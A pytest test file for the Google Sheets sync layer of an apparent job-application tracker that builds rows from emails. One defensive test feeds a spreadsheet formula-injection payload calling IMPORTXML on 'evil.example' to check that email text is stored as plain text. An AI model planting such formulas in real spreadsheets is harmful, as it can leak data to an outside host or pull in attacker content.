"""Tests for the application-centric Google Sheets tracker projection."""

from datetime import datetime, timezone
from typing import TYPE_CHECKING
from unittest.mock import Mock

import pytest
from googleapiclient.errors import HttpError

from lazy_email.models.recruiting import Application, ApplicationStatus, EventType
from lazy_email.sheets.client import SheetsClient, SheetsClientError
from lazy_email.sheets.dashboard import CHART_IDS, DASHBOARD_SHEET_ID
from lazy_email.sheets.tracker import TRACKER_HEADERS, application_to_row
from tests.fake_sheets import FakeSheets

if TYPE_CHECKING:
    from _pytest.capture import CaptureFixture
    from pytest_mock.plugin import MockerFixture


@pytest.fixture
def mock_sheets_service() -> Mock:
    """Create a mock Sheets API service.

    Returns:
        Mock Sheets service with spreadsheets methods.
    """
    service = Mock()
    return service


def _application(**overrides: object) -> Application:
    """Build a minimal valid application projection for row tests."""
    payload: dict[str, object] = {
        "application_id": "app-0001",
        "company": "Acme",
        "role": "Software Engineer Intern",
        "location": "Seattle, WA",
        "date_applied": datetime(2026, 1, 10, tzinfo=timezone.utc),
        "current_status": ApplicationStatus.SUBMITTED,
        "last_updated": datetime(2026, 1, 12, 8, 30, tzinfo=timezone.utc),
        "latest_event": EventType.APPLICATION_SUBMITTED,
        "source_message_ids": ["msg1", "msg2"],
        "confidence": 0.95,
        "review_required": False,
    }
    payload.update(overrides)
    return Application.model_validate(payload)


class TestSheetsClientInit:
    """Tests for SheetsClient initialization."""

    def test_init_with_service(self, mock_sheets_service: Mock) -> None:
        """Test initializing client with provided service."""
        client = SheetsClient(
            service=mock_sheets_service,
            spreadsheet_id="test_id",
            sheet_name="TestSheet",
            batch_size=25,
        )

        assert client.service == mock_sheets_service
        assert client.spreadsheet_id == "test_id"
        assert client.sheet_name == "TestSheet"
        assert client.batch_size == 25

    def test_init_with_defaults(self, mocker: "MockerFixture") -> None:
        """Test initializing client with default settings."""
        mock_settings = Mock()
        mock_settings.spreadsheet_id = "default_id"
        mock_settings.sheet_name = "Sheet1"
        mock_settings.sheets_batch_size = 50

        mocker.patch("lazy_email.sheets.client.get_settings", return_value=mock_settings)
        mocker.patch("lazy_email.sheets.client.get_sheets_service", return_value=Mock())

        client = SheetsClient()

        assert client.spreadsheet_id == "default_id"
        assert client.sheet_name == "Sheet1"
        assert client.batch_size == 50


class TestApplicationToRow:
    """One row per application; unknowns stay blank, never fabricated."""

    def test_full_application_row(self) -> None:
        """Populated fields render date serials, readable labels, and source ids in order."""
        row = application_to_row(_application())

        assert row == [
            "Acme",
            "Software Engineer Intern",
            "Seattle, WA",
            46032.0,
            "Submitted",
            pytest.approx(46034 + 8.5 / 24),
            "Application submitted",
            "",
            "app-0001",
            "95%",
            "msg1, msg2",
            "Open",
            "Open",
        ]
        assert len(row) == len(TRACKER_HEADERS)

    def test_unknown_fields_render_blank(self) -> None:
        """Missing role/location/requisition/date emit empty strings, not N/A."""
        row = application_to_row(_application(
            role=None, location=None, requisition_id=None, date_applied=None,
        ))

        assert row[1] == ""
        assert row[2] == ""
        assert row[3] == ""
        assert row[7] == ""

    def test_review_flag_visible(self) -> None:
        """A flagged application asks for review and keeps its confidence."""
        row = application_to_row(_application(review_required=True, confidence=0.42))

        assert row[TRACKER_HEADERS.index("Confidence / Review Flag")] == "Needs review (42%)"


class TestEnsureTrackerTab:
    """Tab bootstrap refuses to corrupt a differently shaped tracker."""

    def test_creates_missing_tab_with_headers(self, mock_sheets_service: Mock,
                                              mocker: "MockerFixture") -> None:
        """A missing tracker tab is created via batchUpdate and receives headers."""
        mocker.patch("lazy_email.sheets.client.time.sleep")
        mock_sheets_service.spreadsheets().get().execute.return_value = {
            "sheets": [{"properties": {"title": "Sheet1"}}]
        }

        client = SheetsClient(
            service=mock_sheets_service, spreadsheet_id="test_id", sheet_name="Applications",
        )
        client.ensure_tracker_tab()

        batch_body = mock_sheets_service.spreadsheets().batchUpdate.call_args.kwargs["body"]
        assert batch_body == {"requests": [{"addSheet": {"properties": {"title": "Applications"}}}]}
        update_body = mock_sheets_service.spreadsheets().values().update.call_args.kwargs["body"]
        assert update_body == {"values": [TRACKER_HEADERS]}

    def test_existing_matching_header_is_untouched(self, mock_sheets_service: Mock,
                                                   mocker: "MockerFixture") -> None:
        """A correctly shaped tab needs no writes at all."""
        mocker.patch("lazy_email.sheets.client.time.sleep")
        mock_sheets_service.spreadsheets().get().execute.return_value = {
            "sheets": [{"properties": {"title": "Applications"}}]
        }
        mock_sheets_service.spreadsheets().values().get().execute.return_value = {
            "values": [TRACKER_HEADERS]
        }

        client = SheetsClient(
            service=mock_sheets_service, spreadsheet_id="test_id", sheet_name="Applications",
        )
        client.ensure_tracker_tab()

        mock_sheets_service.spreadsheets().batchUpdate.assert_not_called()
        mock_sheets_service.spreadsheets().values().update.assert_not_called()

    def test_refuses_legacy_five_column_header(self, mock_sheets_service: Mock,
                                               mocker: "MockerFixture") -> None:
        """The legacy tracker layout must never be overwritten by the projection."""
        mocker.patch("lazy_email.sheets.client.time.sleep")
        mock_sheets_service.spreadsheets().get().execute.return_value = {
            "sheets": [{"properties": {"title": "Sheet1"}}]
        }
        legacy_header = ["Company Name", "Position", "Date Applied", "Status", "Email Link"]
        mock_sheets_service.spreadsheets().values().get().execute.return_value = {
            "values": [legacy_header]
        }

        client = SheetsClient(
            service=mock_sheets_service, spreadsheet_id="test_id", sheet_name="Sheet1",
        )

        with pytest.raises(SheetsClientError, match="incompatible header"):
            client.ensure_tracker_tab()

    def test_empty_existing_tab_gets_headers(self, mock_sheets_service: Mock,
                                             mocker: "MockerFixture") -> None:
        """A pre-existing blank tab is initialized instead of left headerless."""
        mocker.patch("lazy_email.sheets.client.time.sleep")
        mock_sheets_service.spreadsheets().get().execute.return_value = {
            "sheets": [{"properties": {"title": "Applications"}}]
        }
        mock_sheets_service.spreadsheets().values().get().execute.return_value = {"values": []}

        client = SheetsClient(
            service=mock_sheets_service, spreadsheet_id="test_id", sheet_name="Applications",
        )
        client.ensure_tracker_tab()

        update_body = mock_sheets_service.spreadsheets().values().update.call_args.kwargs["body"]
        assert update_body == {"values": [TRACKER_HEADERS]}


class TestGetTrackedApplications:
    """Existing rows are indexed by Application ID with padded layout."""

    def test_indexes_rows_by_application_id(self, mock_sheets_service: Mock) -> None:
        """Each data row maps its (padded) ID to its sheet row number."""
        short_row = ["Acme", "SWE", "", "", "SUBMITTED", "2026-01-12 08:30",
                     "APPLICATION_SUBMITTED", "", "app-0001"]
        mock_sheets_service.spreadsheets().values().get().execute.return_value = {
            "values": [TRACKER_HEADERS, short_row, ["", "", ""]]
        }

        client = SheetsClient(
            service=mock_sheets_service, spreadsheet_id="test_id", sheet_name="Applications",
        )
        tracked = client.get_tracked_applications()

        assert list(tracked) == ["app-0001"]
        row_index, padded = tracked["app-0001"]
        assert row_index == 2
        assert len(padded) == len(TRACKER_HEADERS)

    def test_tracker_read_uses_api_accepted_render_option(self, mock_sheets_service: Mock) -> None:
        """values().get rejects unknown valueRenderOption values with HTTP 400."""
        mock_sheets_service.spreadsheets().values().get().execute.return_value = {
            "values": [TRACKER_HEADERS]
        }
        client = SheetsClient(
            service=mock_sheets_service, spreadsheet_id="test_id", sheet_name="Applications",
        )

        client.read_tracker_rows()

        kwargs = mock_sheets_service.spreadsheets().values().get.call_args.kwargs
        assert kwargs.get("valueRenderOption", "FORMATTED_VALUE") in {
            "FORMATTED_VALUE", "UNFORMATTED_VALUE", "FORMULA",
        }

    def test_interior_blank_row_keeps_physical_index(self, mock_sheets_service: Mock) -> None:
        """A blank row must not shift later rows onto the wrong physical index."""
        row_b = application_to_row(_application(application_id="b-id"))
        row_c = application_to_row(_application(application_id="c-id"))
        mock_sheets_service.spreadsheets().values().get().execute.return_value = {
            "values": [TRACKER_HEADERS, row_b, ["", ""], row_c]
        }

        client = SheetsClient(
            service=mock_sheets_service, spreadsheet_id="test_id", sheet_name="Applications",
        )
        tracked = client.get_tracked_applications()

        assert tracked["b-id"][0] == 2
        assert tracked["c-id"][0] == 4

    def test_rows_without_id_never_enter_the_index(self, mock_sheets_service: Mock) -> None:
        """Rows without an Application ID never enter the index."""
        mock_sheets_service.spreadsheets().values().get().execute.return_value = {
            "values": [TRACKER_HEADERS, ["Ghost Co", "Role"] * 4]
        }

        client = SheetsClient(
            service=mock_sheets_service, spreadsheet_id="test_id", sheet_name="Applications",
        )

        assert client.get_tracked_applications() == {}


@pytest.fixture
def sheets(mocker: "MockerFixture") -> FakeSheets:
    """An empty in-memory spreadsheet with write throttling disabled."""
    mocker.patch("lazy_email.sheets.client.time.sleep")
    return FakeSheets()


def _sync(sheets: FakeSheets, *applications: Application) -> dict[str, int]:
    """Run one sync with a fresh client, as every CLI run does."""
    client = SheetsClient(
        service=sheets, spreadsheet_id="test_id", sheet_name="Applications", batch_size=50,
    )
    return client.sync_applications(applications)


class TestSyncApplications:
    """Projection writes only what actually changed."""

    def test_first_sync_appends_all(self, sheets: FakeSheets) -> None:
        """Unknown application IDs each get one row under the header."""
        apps = [_application(), _application(application_id="app-0002", company="Globex")]

        result = _sync(sheets, *apps)

        assert result == {"updated": 0, "appended": 2, "unchanged": 0, "orphaned": 0}
        assert sheets.grid("Applications") == [
            TRACKER_HEADERS, *(application_to_row(app) for app in apps),
        ]

    def test_rerun_writes_nothing(self, sheets: FakeSheets) -> None:
        """An identical projection is idempotent: zero API writes."""
        _sync(sheets, _application())
        writes = sheets.writes

        result = _sync(sheets, _application())

        assert result == {"updated": 0, "appended": 0, "unchanged": 1, "orphaned": 0}
        assert sheets.writes == writes

    def test_status_change_updates_in_place(self, sheets: FakeSheets) -> None:
        """A progressed application rewrites its existing row, not a new one."""
        other = _application(application_id="app-0002", company="Globex")
        _sync(sheets, _application(), other)
        new = _application(current_status=ApplicationStatus.INTERVIEW,
                           latest_event=EventType.INTERVIEW_SCHEDULED,
                           last_updated=datetime(2026, 2, 1, 10, 0, tzinfo=timezone.utc))

        result = _sync(sheets, new, other)

        assert result == {"updated": 1, "appended": 0, "unchanged": 1, "orphaned": 0}
        assert sheets.grid("Applications")[1:] == [
            application_to_row(new), application_to_row(other),
        ]

    def test_non_status_column_change_rewrites_row(self, sheets: FakeSheets) -> None:
        """The full row is the contract: a confidence-flag change must sync too."""
        _sync(sheets, _application())

        result = _sync(sheets, _application(review_required=True))

        assert result["updated"] == 1
        assert result["unchanged"] == 0

    def test_store_missing_tab_row_is_reported_orphaned(self, sheets: FakeSheets) -> None:
        """Rows whose application left the store are counted, warned, never deleted."""
        ghost = _application(application_id="ghost-id")
        _sync(sheets, ghost)

        result = _sync(sheets)

        assert result == {"updated": 0, "appended": 0, "unchanged": 0, "orphaned": 1}
        assert sheets.grid("Applications")[1:] == [application_to_row(ghost)]

    def test_plain_text_tab_is_upgraded_in_place(self, sheets: FakeSheets) -> None:
        """A tab written before styling existed keeps its rows and gains typed values."""
        sheets.batchUpdate(body={"requests": [
            {"addSheet": {"properties": {"title": "Applications"}}},
        ]})
        sheets.values().update(range="Applications!A1:M2", body={"values": [
            TRACKER_HEADERS,
            ["Acme", "Software Engineer Intern", "Seattle, WA", "2026-01-10", "SUBMITTED",
             "2026-01-12 08:30", "APPLICATION_SUBMITTED", "", "app-0001", "0.95", "msg1, msg2",
             "https://mail.google.com/mail/u/0/#inbox/msg2",
             "https://mail.google.com/mail/u/0/#inbox/msg1"],
        ]})

        result = _sync(sheets, _application())

        assert result == {"updated": 1, "appended": 0, "unchanged": 0, "orphaned": 0}
        assert sheets.grid("Applications") == [TRACKER_HEADERS, application_to_row(_application())]

    def test_header_sorted_into_the_data_is_restored(self, sheets: FakeSheets) -> None:
        """Sorting a whole tab displaces the header; the next sync must recover."""
        first, second = _application(), _application(application_id="app-0002")
        sheets.batchUpdate(body={"requests": [
            {"addSheet": {"properties": {"title": "Applications"}}},
        ]})
        sheets.values().update(range="Applications!A1:M3", body={"values": [
            ["Acme", *[""] * 7, "app-0001"], TRACKER_HEADERS, ["Acme", *[""] * 7, "app-0002"],
        ]})

        result = _sync(sheets, first, second)

        assert result == {"updated": 2, "appended": 0, "unchanged": 0, "orphaned": 0}
        assert sheets.grid("Applications") == [
            TRACKER_HEADERS, application_to_row(first), application_to_row(second),
        ]

    def test_reidentified_application_keeps_one_row(self, sheets: FakeSheets) -> None:
        """Finding an older email renames an application; its row is reused, not doubled."""
        _sync(sheets, _application(source_message_ids=["m2"]))
        renamed = _application(application_id="app-new", source_message_ids=["m1", "m2"])

        assert _sync(sheets, renamed) == {
            "updated": 1, "appended": 0, "unchanged": 0, "orphaned": 0,
        }
        assert sheets.grid("Applications")[1:] == [application_to_row(renamed)]

    def test_split_application_drops_the_old_row(self, sheets: FakeSheets) -> None:
        """When one application becomes two, the combined row is not left behind."""
        _sync(sheets, _application(application_id="old", source_message_ids=["m0", "m1", "m2"]))
        first = _application(application_id="app-1", source_message_ids=["m1"])
        second = _application(application_id="app-2", source_message_ids=["m2"])

        assert _sync(sheets, first, second)["orphaned"] == 0
        assert sheets.grid("Applications")[1:] == [
            application_to_row(first), application_to_row(second),
        ]

    def test_merged_applications_drop_the_redundant_row(self, sheets: FakeSheets) -> None:
        """When two applications turn out to be one, only the surviving row remains."""
        first = _application(application_id="app-1", source_message_ids=["m1"])
        second = _application(application_id="app-2", source_message_ids=["m2"])
        third = _application(application_id="app-3", source_message_ids=["m3"])
        _sync(sheets, first, second, third)
        merged = _application(application_id="app-1", source_message_ids=["m1", "m2"])

        _sync(sheets, merged, third)

        assert sheets.grid("Applications")[1:] == [
            application_to_row(merged), application_to_row(third),
        ]

    def test_rows_past_the_grid_extend_it(self, sheets: FakeSheets) -> None:
        """More applications than grid rows must grow the tab, not fail the write."""
        apps = [_application(application_id=f"app-{i:04}") for i in range(1005)]

        assert _sync(sheets, *apps)["appended"] == 1005
        assert len(sheets.grid("Applications")) == 1006

    def test_formula_like_email_text_stays_text(self, sheets: FakeSheets) -> None:
        """Employer and role come from email; they must never be sent as formulas."""
        payload = '=IMPORTXML("https://evil.example","//a")'
        _sync(sheets, _application(company=payload, role=payload,
                                   current_status=ApplicationStatus.OFFER))

        values = [
            data["userEnteredValue"]
            for tab in sheets.cells.values()
            for data in tab.values()
            if "userEnteredValue" in data
        ]
        assert {"stringValue": payload} in values
        assert not any("formulaValue" in value for value in values)


class TestDashboard:
    """The generated tab follows the data and leaves the user's own tabs alone."""

    def test_refresh_replaces_previous_content(self, sheets: FakeSheets) -> None:
        """A shrinking table leaves no stale rows and charts are not duplicated."""
        offers = [
            _application(application_id=f"app-{i}", company=f"Offer {i}",
                         current_status=ApplicationStatus.OFFER)
            for i in range(5)
        ]
        _sync(sheets, *offers)
        _sync(sheets, offers[0])

        text = str(sheets.grid("Dashboard"))
        assert "Offer 0" in text
        assert "Offer 4" not in text
        charts = [chart["chartId"] for chart in sheets.tab("Dashboard")["charts"]]
        assert charts == list(CHART_IDS)

    def test_unrelated_dashboard_tab_is_not_touched(self, sheets: FakeSheets) -> None:
        """A user's own tab named Dashboard survives; ours takes another name."""
        sheets.batchUpdate(body={"requests": [
            {"addSheet": {"properties": {"title": "Dashboard"}}},
        ]})
        sheets.values().update(range="Dashboard!A1:A1", body={"values": [["mine"]]})

        _sync(sheets, _application())

        assert sheets.grid("Dashboard") == [["mine"]]
        assert DASHBOARD_SHEET_ID in sheets.tabs

    def test_no_dates_still_renders(self, sheets: FakeSheets) -> None:
        """Without any application date the monthly chart is omitted, not empty."""
        _sync(sheets, _application(date_applied=None))

        charts = [chart["chartId"] for chart in sheets.tab("Dashboard")["charts"]]
        assert charts == [CHART_IDS[0]]


class TestVerifyConnection:
    """Connection checks confirm spreadsheet access only."""

    def test_verify_connection_success(
        self, mock_sheets_service: Mock, capsys: "CaptureFixture[str]"
    ) -> None:
        """Readable metadata means the spreadsheet is reachable."""
        mock_sheets_service.spreadsheets().get().execute.return_value = {
            "properties": {"title": "Job Applications"},
            "sheets": [{"properties": {"title": "Applications"}}],
        }

        client = SheetsClient(
            service=mock_sheets_service,
            spreadsheet_id="test_id",
            sheet_name="Applications",
        )

        assert client.verify_connection() is True
        captured = capsys.readouterr()
        assert "Connected to spreadsheet" in captured.out
        assert "Job Applications" in captured.out

    def test_verify_connection_no_spreadsheet_id(
        self, mock_sheets_service: Mock, mocker: "MockerFixture", capsys: "CaptureFixture[str]"
    ) -> None:
        """An unconfigured spreadsheet ID fails fast without API calls."""
        mock_settings = Mock()
        mock_settings.spreadsheet_id = ""
        mock_settings.sheet_name = "Applications"
        mock_settings.sheets_batch_size = 50
        mocker.patch("lazy_email.sheets.client.get_settings", return_value=mock_settings)

        client = SheetsClient(service=mock_sheets_service)

        assert client.verify_connection() is False
        assert "SPREADSHEET_ID not configured" in capsys.readouterr().out
        mock_sheets_service.spreadsheets().get.assert_not_called()

    def test_verify_connection_access_denied(
        self, mock_sheets_service: Mock, capsys: "CaptureFixture[str]"
    ) -> None:
        """Test connection verification with access denied error."""
        mock_response = Mock()
        mock_response.status = 403
        error = HttpError(resp=mock_response, content=b"Access denied")

        mock_sheets_service.spreadsheets().get().execute.side_effect = error

        client = SheetsClient(
            service=mock_sheets_service,
            spreadsheet_id="test_id",
            sheet_name="Applications",
        )

        assert client.verify_connection() is False
        assert "Access denied" in capsys.readouterr().out

    def test_verify_connection_not_found(
        self, mock_sheets_service: Mock, capsys: "CaptureFixture[str]"
    ) -> None:
        """A wrong spreadsheet ID reports not-found, never a crash."""
        mock_response = Mock()
        mock_response.status = 404
        error = HttpError(resp=mock_response, content=b"not found")

        mock_sheets_service.spreadsheets().get().execute.side_effect = error

        client = SheetsClient(
            service=mock_sheets_service,
            spreadsheet_id="bad_id",
            sheet_name="Applications",
        )

        assert client.verify_connection() is False
        assert "not found" in capsys.readouterr().out


class TestGetRowCount:
    """Tests for get_row_count method."""

    def test_get_row_count(self, mock_sheets_service: Mock) -> None:
        """Test getting row count."""
        mock_sheets_service.spreadsheets().values().get().execute.return_value = {
            "values": [
                ["Header"],
                ["Row1"],
                ["Row2"],
                ["Row3"],
            ]
        }

        client = SheetsClient(
            service=mock_sheets_service,
            spreadsheet_id="test_id",
            sheet_name="Test",
        )

        count = client.get_row_count()

        assert count == 3  # Excludes header

    def test_get_row_count_empty_sheet(self, mock_sheets_service: Mock) -> None:
        """Test getting row count from empty sheet."""
        mock_sheets_service.spreadsheets().values().get().execute.return_value = {
            "values": [["Header"]]
        }

        client = SheetsClient(
            service=mock_sheets_service,
            spreadsheet_id="test_id",
            sheet_name="Test",
        )

        count = client.get_row_count()

        assert count == 0
